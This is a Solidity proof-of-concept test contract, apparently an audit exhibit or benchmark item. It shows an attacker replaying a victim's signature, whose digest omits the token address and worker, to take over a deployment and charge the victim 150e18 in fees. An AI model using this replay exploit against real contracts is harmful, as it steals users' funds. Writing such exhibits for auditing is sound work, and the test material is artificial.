// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9013_L10b1_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address victim = vm.addr(0xA11CE);
        address attacker = address(0xA77AC);
        address worker = address(0xBEEF);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Protocol setup: enable mockToken as payment token with a real cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 50e18);

        // Victim funds and approves the protocol (normal setup).
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        // Victim signs a deployment digest. The digest binds only
        // (projectId, base64Proposal, serverURL) -- NOT tokenAddress or worker.
        bytes32 pid = bytes32(uint256(0x1234));
        string memory proposal = "proposal";
        string memory url = "app.crestal.network";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 beforeBal = mockToken.balanceOf(victim);

        // Attacker replays the victim's signature, substituting a costly token
        // and their own worker. The victim is charged CREATE_AGENT_OP.
        vm.startPrank(attacker);
        bytes32 reqId =
            blueprint.createAgentWithTokenWithSig(pid, proposal, worker, url, address(mockToken), sig);

        // Attacker is now the recorded deployment owner: can redirect the
        // victim-funded deployment and charge the victim UPDATE fees.
        blueprint.updateWorkerDeploymentConfig(address(mockToken), pid, reqId, "evil-config");
        vm.stopPrank();

        uint256 afterBal = mockToken.balanceOf(victim);
        assertLt(afterBal, beforeBal, "victim did not lose funds");
        // Victim lost both the create fee (100e18) and the update fee (50e18).
        assertEq(beforeBal - afterBal, 150e18, "unexpected loss amount");
    }
}

